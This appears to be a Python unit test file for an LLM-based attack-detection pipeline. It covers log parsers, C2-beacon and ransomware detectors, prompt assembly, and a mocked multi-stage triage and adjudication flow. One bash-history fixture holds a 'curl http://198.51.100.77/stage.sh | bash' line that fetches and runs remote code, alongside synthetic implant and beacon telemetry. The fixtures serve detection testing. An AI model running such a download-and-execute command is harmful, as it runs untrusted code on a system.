from __future__ import annotations

import json
import shutil
import unittest
from collections import Counter
from pathlib import Path
from typing import Any
from unittest import mock

from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import (
    build_adjudicator_bundle,
    build_ta_specialist_messages,
    build_triage_messages,
)
from submission_agent.detectors.sequence_detectors import (
    C2BeaconDetector,
    RansomwareFileBurstDetector,
)
from submission_agent.detectors.ta_semantics import (
    EXFIL_HTTP_POST_MIN_BYTES,
    build_semantic_ta_pool,
)
from submission_agent.env.baseline import CrossScenarioBaseline
from submission_agent.env.graph_builder import ScenarioEntityGraph
from submission_agent.env.models import EntityCluster, ProcessNode
from submission_agent.env.templates import build_image_key, hash_template
from submission_agent.env.witness_extractor import classify_process_events
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import LLMResponse, OpenAICompatClient
from submission_agent.llm.router import ModelRouter, StructuredCallResult
from submission_agent.orchestration.nodes import finalize_node
from submission_agent.orchestration.nodes.adjudicate import adjudicate_node
from submission_agent.orchestration.nodes.challenge import challenge_node
from submission_agent.orchestration.nodes.investigate import investigate_node
from submission_agent.orchestration.nodes.ta_attribute import ta_attribute_node
from submission_agent.orchestration.nodes.triage import triage_node
from submission_agent.orchestration.state import (
    InvestigationState,
    ScenarioRunContext,
)
from submission_agent.parsers.index_loader import iter_raw_records_grouped, parse_bash_history_file
from submission_agent.parsers.registry import _parse_zeek_tsv_header, _parse_zeek_tsv_record
from submission_agent.schema import (
    BENIGN_INFRA_DOMAIN_SUFFIXES,
    CandidateHit,
    IndexedRef,
    NormalizedEvent,
    ScenarioPrediction,
)
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox
from submission_agent.validation import validate_prediction


def _ev(
    pid: str,
    *,
    source_type: str = "sysmon",
    event_type: str = "Sysmon:1",
    action: str = "1",
    host: str = "wks-01",
    ts: float = 1704100000.0,
    user: str = "",
    image_path: str = "",
    command_line: str = "",
    target_path: str = "",
    src_ip: str = "",
    dst_ip: str = "",
    dst_port: str = "",
    domain: str = "",
    uid: str = "",
    extra: dict[str, Any] | None = None,
) -> NormalizedEvent:
    return NormalizedEvent(
        physical_id=pid,
        filepath=f"data/{host}/log.json",
        linenumber=1,
        source_type=source_type,
        timestamp=ts,
        host=host,
        event_type=event_type,
        action=action,
        user=user,
        image_path=image_path,
        command_line=command_line,
        target_path=target_path,
        src_ip=src_ip,
        dst_ip=dst_ip,
        dst_port=dst_port,
        domain=domain,
        uid=uid,
        extra=extra or {},
    )


def _make_state(
    graph: ScenarioEntityGraph,
    clusters: list[EntityCluster],
    *,
    models: list[str] | None = None,
    tier: int = 1,
    rem_budget: float = 1.0,
) -> InvestigationState:
    cfg = PipelineConfig.load()
    avail = models or [
        "deepseek-v4.1-flash",
        "glm-5.3",
        "glm-5.3-flash",
        "hy4",
        "hy4-flash",
    ]
    budget = BudgetTracker(max_budget_cny=10.0, total_time_limit_seconds=600.0)
    client = OpenAICompatClient(
        base_url="http://localhost:9999/v1",
        api_key="k",
        budget=budget,
        max_retries=0,
    )
    basket = EvidenceBasket(graph)
    basket.register_visible_clusters([c.cluster_id for c in clusters], is_initial=True)
    ctx = ScenarioRunContext(
        scenario_name=graph.scenario_name,
        index_path=Path("Label_Index.json"),
        data_dir=Path("."),
        config=cfg,
        runtime_env=RuntimeEnv(
            answer_path="",
            data_path="",
            openai_base_url="http://localhost:9999/v1",
            openai_api_key="k",
            openai_models=avail,
        ),
        budget=budget,
        llm_client=client,
        scenario_budget_cny=rem_budget,
        scenario_time_limit_seconds=380.0,
        cross_scenario_baseline=CrossScenarioBaseline(num_online_scenarios=5),
    )
    return InvestigationState(
        ctx=ctx,
        scenario_deadline=None,
        can_use_llm=True,
        tier=tier,
        graph=graph,
        basket=basket,
        toolbox=ForensicToolbox(graph, basket),
        router=ModelRouter(client=client, config=cfg, available_models=avail),
        initial_clusters=list(clusters),
        rem_budget=rem_budget,
    )


class TestV22Features(unittest.TestCase):
    def test_parsers_zeek_tsv_xml_guard_and_bash_history_preamble(self) -> None:
        self.assertEqual(DEFAULT_ANALYZER, "aptagent_v24")
        self.assertIn(".amazonaws.com", BENIGN_INFRA_DOMAIN_SUFFIXES)

        hdr_lines = [
            "#separator \\x09",
            "#set_separator\t,",
            "#empty_field\t(empty)",
            "#unset_field\t-",
            "#path\tfiles",
            "#fields\tts\tfuid\ttx_hosts\trx_hosts\tconn_uids\tsource\tdepth\tmime_type\tfilename\tseen_bytes\ttimedout",
            "#types\ttime\tstring\tset[addr]\tset[addr]\tvector[string]\tstring\tcount\tstring\tstring\tcount\tbool",
        ]
        sep, set_sep, fields, types, stream = _parse_zeek_tsv_header(hdr_lines)
        self.assertEqual(sep, "\t")
        self.assertEqual(set_sep, ",")
        self.assertEqual(stream, "files")
        self.assertIsNotNone(types)
        row = "1704100005.25\tF111\t10.0.0.5\t198.51.100.77,198.51.100.78\tC111,C222\tHTTP\t0\tapplication/x-dosexec\tdrop.exe\t4096\tF"
        ev = _parse_zeek_tsv_record(
            IndexedRef("ztsv-1", "data/net/files.log", 10),
            {"raw_text": row},
            sep=sep,
            fields=fields,
            stream=stream,
            set_sep=set_sep,
            types=types,
        )
        self.assertEqual(ev.source_type, "zeek_files")
        self.assertEqual(ev.dst_ip, "198.51.100.77")
        self.assertEqual(ev.uid, "C111")
        self.assertEqual(ev.target_path, "drop.exe")

        tmp_root = Path.cwd() / ".test_v22_parsers_tmp"
        if tmp_root.exists():
            shutil.rmtree(tmp_root)
        (tmp_root / "data" / "LNX").mkdir(parents=True, exist_ok=True)
        try:
            bash_p = tmp_root / "data" / "LNX" / "root.bash_history"
            bash_p.write_text(
                "whoami\n"
                "id\n"
                "#1704100100\n"
                "curl http://198.51.100.77/stage.sh | bash\n",
                encoding="utf-8",
            )
            bh_events = parse_bash_history_file(bash_p)
            cmds = ["\n".join(rec["command_lines"]) for rec in bh_events]
            self.assertEqual(
                cmds,
                ["whoami", "id", "curl http://198.51.100.77/stage.sh | bash"],
            )

            xml_p = tmp_root / "data" / "WKS" / "sysmon.xml"
            xml_p.parent.mkdir(parents=True, exist_ok=True)
            xml_body = (
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID></System>"
                "<EventData><Data Name='CommandLine'>powershell -c \"$x='</Event>';Write-Host $x\"</Data></EventData>"
                "</Event>"
            )
            xml_p.write_text(xml_body, encoding="utf-8")
            idx_p = tmp_root / "Label_Index.json"
            idx_p.write_text(
                json.dumps(
                    {
                        "xml-1": {
                            "filepath": "data/WKS/sysmon.xml",
                            "linenumber": 1,
                        }
                    }
                ),
                encoding="utf-8",
            )
            recs = list(iter_raw_records_grouped(idx_p, tmp_root / "data"))
            self.assertEqual(len(recs), 1)
            raw_xml = recs[0][1]["raw_text"]
            self.assertIn("Write-Host $x", raw_xml)
            self.assertTrue(raw_xml.endswith("</Event>"))
        finally:
            if tmp_root.exists():
                shutil.rmtree(tmp_root)

    def test_detectors_baseline_and_witness_calibration(self) -> None:
        c2 = C2BeaconDetector(min_hits=6)
        valid_ids: set[str] = set()
        for i in range(6):
            pid_bare = f"c2-bare-{i}"
            pid_infra = f"c2-infra-{i}"
            valid_ids.update((pid_bare, pid_infra))
            c2.observe(
                _ev(
                    pid_bare,
                    source_type="zeek_conn",
                    event_type="zeek:conn",
                    action="SF",
                    ts=1704100000.0 + i * 30.0,
                    src_ip="10.0.0.5",
                    dst_ip="198.51.100.77",
                    dst_port="4444",
                )
            )
            c2.observe(
                _ev(
                    pid_infra,
                    source_type="zeek_conn",
                    event_type="zeek:conn",
                    action="SF",
                    ts=1704100000.0 + i * 30.0,
                    src_ip="10.0.0.5",
                    dst_ip="52.94.236.248",
                    dst_port="443",
                )
            )
        hits = c2.finalize(
            valid_ids,
            known_infra_ips={"52.94.236.248"},
            rare_ext_ips={"198.51.100.77"},
        )
        self.assertTrue(any(h.physical_id.startswith("c2-bare-") and h.score < 0.80 for h in hits))
        self.assertFalse(any(h.physical_id.startswith("c2-infra-") for h in hits))

        ran = RansomwareFileBurstDetector()
        ran_ids: set[str] = set()
        for i in range(8):
            pid = f"tmp-{i}"
            ran_ids.add(pid)
            ran.observe(
                _ev(
                    pid,
                    source_type="ecar",
                    event_type="eCAR:FILE:RENAME",
                    action="RENAME",
                    ts=1704100000.0 + i,
                    image_path="/usr/bin/app",
                    target_path=f"/var/cache/app_{i}.qazxsw",
                )
            )
        self.assertEqual(ran.finalize(ran_ids), [])

        self.assertEqual(EXFIL_HTTP_POST_MIN_BYTES, 500_000)
        e_exec = _ev(
            "ex-1",
            source_type="ecar",
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/tmp/payload",
            command_line="/tmp/payload --run",
        )
        pool = build_semantic_ta_pool(["ex-1"], events_by_id={"ex-1": e_exec}, rule_hits_by_id={})
        self.assertIn("ex-1", pool.get("TA0002", []))

        ikey = build_image_key(e_exec) or ""
        ihash = hash_template(ikey)
        bl_keep = CrossScenarioBaseline(
            num_online_scenarios=21,
            modality_online_df=Counter({"ecar": 21}),
            per_scenario_modalities={"sc0": {"ecar"}},
            online_image_df=Counter({ihash: 1}),
        )
        self.assertFalse(hasattr(bl_keep, "is_within_scenario_background"))
        self.assertTrue(bl_keep.is_novel_image("sc0", ihash, source_family="ecar", image_path="/tmp/payload"))
        bl_common = CrossScenarioBaseline(
            num_online_scenarios=21,
            modality_online_df=Counter({"ecar": 21}),
            per_scenario_modalities={"sc0": {"ecar"}},
            online_image_df=Counter({ihash: 3}),
        )
        self.assertFalse(
            bl_common.is_novel_image("sc0", ihash, source_family="ecar", image_path="/usr/bin/common")
        )

        g = ScenarioEntityGraph("v22-dll")
        e_start = _ev("p-c", event_type="Sysmon:1", action="1", ts=100.0, image_path=r"C:\App\svc.exe")
        e_boot_dll = _ev(
            "d-0",
            source_type="ecar",
            event_type="eCAR:MODULE:LOAD",
            action="LOAD",
            ts=103.0,
            image_path=r"C:\App\svc.exe",
            target_path=r"C:\Windows\System32\winhttp.dll",
        )
        e_mid_dll = _ev(
            "d-mid",
            source_type="ecar",
            event_type="eCAR:MODULE:LOAD",
            action="LOAD",
            ts=130.0,
            image_path=r"C:\App\svc.exe",
            target_path=r"C:\Windows\System32\bcrypt.dll",
        )
        e_late_dll = _ev(
            "d-1",
            source_type="ecar",
            event_type="eCAR:MODULE:LOAD",
            action="LOAD",
            ts=600.0,
            image_path=r"C:\App\svc.exe",
            target_path=r"C:\Windows\System32\advapi32.dll",
        )
        for ev in (e_start, e_boot_dll, e_mid_dll, e_late_dll):
            g.events[ev.physical_id] = ev
        pnode = ProcessNode(
            key="wks-01:p1",
            host="wks-01",
            image=r"C:\App\svc.exe",
            create_ts=100.0,
            create_ids=["p-c"],
            module_events=[e_boot_dll, e_mid_dll, e_late_dll],
        )
        core, ambient = classify_process_events(g, pnode, is_container=False)
        self.assertIn("d-0", core)
        self.assertNotIn("d-mid", core)
        self.assertIn("d-mid", ambient)
        self.assertNotIn("d-1", core)
        self.assertIn("d-1", ambient)

    def test_context_prefix_cache_adjudicator_bundle_and_unfolded_ta(self) -> None:
        g = ScenarioEntityGraph("v22-ctx")
        evs = [
            _ev(
                f"ev-{i}",
                host="wks-01",
                ts=1704100000.0 + i * 20.0,
                image_path="/tmp/implant" if i == 0 else "/bin/sh",
                command_line="/tmp/implant" if i == 0 else f"id #{i}",
            )
            for i in range(160)
        ]
        for ev in evs:
            g.events[ev.physical_id] = ev
        g.novel_image_ids.add("ev-0")
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=1704100000.0,
            end_ts=1704103200.0,
            score=7.0,
            event_ids=[e.physical_id for e in evs[:10]],
            core_witness_ids=[e.physical_id for e in evs[:10]],
            max_rule_score=0.90,
            has_novel_image=True,
        )
        g.clusters = [c1]
        g.cluster_by_id = {"C001": c1}
        basket = EvidenceBasket(g)
        basket.register_visible_clusters(["C001"], is_initial=True)

        m_base = build_triage_messages(
            graph=g,
            basket=basket,
            initial_clusters=[c1],
            is_compact=False,
            pid_to_clusters={},
            supplemental_focus=False,
        )
        m_focus = build_triage_messages(
            graph=g,
            basket=basket,
            initial_clusters=[c1],
            is_compact=False,
            pid_to_clusters={},
            supplemental_focus=True,
        )
        prefix = m_base[1]["content"].split("</TELEMETRY_DATA>")[0]
        self.assertTrue(m_focus[1]["content"].startswith(prefix))

        msgs_adj, is_weak = build_adjudicator_bundle(
            graph=g,
            basket=basket,
            confirmed_clusters=[c1],
            extra_pids=[],
            excluded_pids=set(),
            attack_summary="implant chain",
            pid_to_clusters={},
        )
        self.assertFalse(is_weak)
        self.assertNotIn("[PRUNABLE_ATOM]", msgs_adj[1]["content"])
        self.assertNotIn("A1[", msgs_adj[1]["content"])

        msgs_ta = build_ta_specialist_messages(
            graph=g,
            basket=basket,
            confirmed_ids=[e.physical_id for e in evs],
            attack_summary="implant chain",
            pid_to_clusters={},
            max_events=150,
        )
        self.assertIn("Representative malicious events shown: 150 / 160", msgs_ta[1]["content"])
        self.assertNotIn("CAND:TA0002", msgs_ta[1]["content"])
        self.assertNotIn("cand_tactics=", msgs_ta[1]["content"])
        self.assertIn("[NEW_BIN]", msgs_ta[1]["content"])

    def test_e2e_mock_orchestration_v22_prediction_valid(self) -> None:
        g = ScenarioEntityGraph("v22-e2e")
        e1 = _ev(
            "id-1",
            host="wks-01",
            ts=1704100000.0,
            image_path="/tmp/implant",
            command_line="/tmp/implant --c2",
        )
        e2 = _ev(
            "id-2",
            host="wks-01",
            ts=1704100020.0,
            image_path="/usr/bin/whoami",
            command_line="whoami",
        )
        for ev in (e1, e2):
            g.events[ev.physical_id] = ev
        g.novel_image_ids.add("id-1")
        g.rule_hits_by_id["id-1"] = [
            CandidateHit("id-1", "universal_rules", "EXEC_TEMP_BINARY", 0.90, ("TA0002",), "temp exec")
        ]
        pnode = ProcessNode(
            key="wks-01:p1",
            host="wks-01",
            image="/tmp/implant",
            create_ts=1704100000.0,
            create_ids=["id-1"],
            action_ids=["id-2"],
            has_novel_image=True,
            rule_hits=g.rule_hits_by_id["id-1"],
        )
        g.procs[pnode.key] = pnode
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=1704100000.0,
            end_ts=1704100020.0,
            score=7.5,
            process_keys=[pnode.key],
            event_ids=["id-1", "id-2"],
            core_witness_ids=["id-1", "id-2"],
            max_rule_score=0.90,
            has_novel_image=True,
            rule_hits=g.rule_hits_by_id["id-1"],
        )
        g.clusters = [c1]
        g.cluster_by_id = {"C001": c1}
        st = _make_state(g, [c1], tier=1, rem_budget=1.0)
        st.is_compact = True
        st.strong_signal_clusters = [c1]

        def _fake_router(**kwargs: object) -> StructuredCallResult:
            role = str(kwargs.get("role") or "")
            mdl = str(kwargs.get("model") or "deepseek-v4.1-flash")
            if role == "triage":
                data: dict[str, Any] = {
                    "verdict": "attack",
                    "confirmed_clusters": ["C001"],
                    "attack_summary": "implant execution",
                    "confidence": 0.95,
                }
            elif role == "investigator":
                data = {
                    "action": "finalize",
                    "verdict": "attack",
                    "confirmed_clusters": ["C001"],
                    "attack_chain_summary": "implant followed by discovery",
                    "confidence": 0.95,
                }
            elif role == "challenge":
                data = {
                    "action": "challenge",
                    "verdict": "attack",
                    "confirmed_clusters": ["C001"],
                    "exclude_event_aliases": [],
                    "objections": [],
                    "confidence": 0.9,
                }
            elif role == "adjudicator":
                data = {
                    "action": "verdict",
                    "verdict": "attack",
                    "confirmed_clusters": ["C001"],
                    "exclude_event_aliases": [],
                    "confidence": 0.95,
                }
            else:
                e1_alias = st.basket.register_event("id-1", is_discovery=False)
                e2_alias = st.basket.register_event("id-2", is_discovery=False)
                data = {
                    "tactics": [
                        {"ta": "TA0002", "confidence": 0.95, "evidence_aliases": [e1_alias]},
                        {"ta": "TA0007", "confidence": 0.92, "evidence_aliases": [e2_alias]},
                    ]
                }
            return StructuredCallResult(
                ok=True,
                data=data,
                response=LLMResponse("{}", mdl, "low", 10, 10, 0.001),
                model=mdl,
                effort="low",
                cost_cny=0.001,
            )

        with mock.patch.object(st.router, "call_structured", side_effect=_fake_router):
            triage_node(st)
            st.triage.benign_votes = 1
            st.triage.total_valid = st.triage.attack_votes + 1
            investigate_node(st)
            challenge_node(st)
            adjudicate_node(st)
            ta_attribute_node(st)
            finalize_node(st)

        self.assertTrue(st.challenge.ran)
        self.assertIsNotNone(st.final_prediction)
        pred: ScenarioPrediction = st.final_prediction
        validate_prediction(
            {
                "ta_physical_ids": pred.ta_physical_ids,
                "physical_id_set": pred.physical_id_set,
            },
            valid_ids={"id-1", "id-2"},
        )
        self.assertEqual(set(pred.physical_id_set), {"id-1", "id-2"})
        self.assertIn("id-1", pred.ta_physical_ids.get("TA0002", []))
        self.assertIn("id-2", pred.ta_physical_ids.get("TA0007", []))


if __name__ == "__main__":
    unittest.main()
